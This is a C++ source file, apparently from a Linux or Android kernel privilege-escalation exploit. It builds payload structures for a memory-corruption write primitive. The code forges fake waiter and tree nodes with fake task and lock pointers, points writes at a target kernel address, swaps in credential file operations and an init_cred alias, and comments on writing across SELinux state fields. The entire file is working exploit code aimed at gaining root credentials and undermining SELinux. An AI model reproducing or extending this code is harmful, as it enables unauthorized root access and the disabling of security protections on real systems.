#include "memory/payload_builder.h"

#include <cstring>
#include <span>

using namespace lsprivilege;

namespace {
    bool span_store64(std::span<std::byte> bytes, size_t offset,
                      uint64_t value) noexcept {
        if (offset > bytes.size() || sizeof(value) > bytes.size() - offset) {
            return false;
        }
        memcpy(bytes.data() + offset, &value, sizeof(value));
        return true;
    }
}

namespace lsprivilege::memory {
    bool encode_compact_waiter(std::span<std::byte> waiter,
                               const WriteRequest &request,
                               const PayloadWriteLayout &layout) noexcept {
        if (waiter.size() < kCompactWaiterBytes) return false;
        if (layout.right) {
            return span_store64(waiter, 0x18, layout.right) &&
                   span_store64(waiter, 0x20, 0) &&
                   span_store64(waiter, 0x28, request.target);
        }
        return span_store64(waiter, 0x18, layout.parent) &&
               span_store64(waiter, 0x20, layout.right) &&
               span_store64(waiter, 0x28, layout.left);
    }

    bool encode_multicast_erase_node(std::span<std::byte> buffer,
                                     size_t waiter_offset, size_t task_offset,
                                     size_t lock_offset, uintptr_t node_parent_color,
                                     uintptr_t node_child, uintptr_t fake_task,
                                     uintptr_t fake_lock) noexcept {
        return span_store64(buffer, waiter_offset + 0x00, node_parent_color) &&
               span_store64(buffer, waiter_offset + 0x08, node_child) &&
               span_store64(buffer, waiter_offset + 0x10, 0) &&
               span_store64(buffer, waiter_offset + 0x18, 0) &&
               span_store64(buffer, waiter_offset + 0x20, 0) &&
               span_store64(buffer, waiter_offset + 0x28, 0) &&
               span_store64(buffer, waiter_offset + task_offset, fake_task) &&
               span_store64(buffer, waiter_offset + lock_offset, fake_lock) &&
               span_store64(buffer, waiter_offset + 0x40, 0) &&
               span_store64(buffer, waiter_offset + 0x44, 140);
    }

    PayloadWriteLayout payload_write_layout(
        const WriteRequest *request, uintptr_t page_base,
        uintptr_t default_fops, uintptr_t credential_fops,
        uintptr_t init_cred_alias) {
        PayloadWriteLayout layout = {
            .fops = default_fops,
        };
        if (!request || request->mode == WriteMode::Disabled) return layout;

        if (request->preserve_child) {
            layout.right = request->mode == WriteMode::Credential
                               ? init_cred_alias
                               : page_base + 0x100;
        }
        if (request->mode == WriteMode::Credential) {
            layout.fops = credential_fops;
            layout.needs_credential_copy = true;
        }
        layout.parent = request->target - 8;
        return layout;
    }

    int32_t payload_write_layout_matches_request(
        const WriteRequest *request, const PayloadWriteLayout *layout) {
        if (!request || !layout || request->mode == WriteMode::Disabled) return 0;
        return request->preserve_child ? layout->right != 0 : layout->right == 0;
    }

    int32_t payload_write_layout_accepts_page(
        const WriteRequest *request, const PayloadWriteLayout *layout) {
        if (!payload_write_layout_matches_request(request, layout)) return 0;
        /* W1 stores its page-derived value across selinux_state fields. An even
         * byte 2 clears `initialized` and breaks every subsequent SID lookup. */
        if (request->mode == WriteMode::Zero && request->preserve_child &&
            ((layout->right >> 16) & 1) == 0)
            return 0;
        return 1;
    }
}
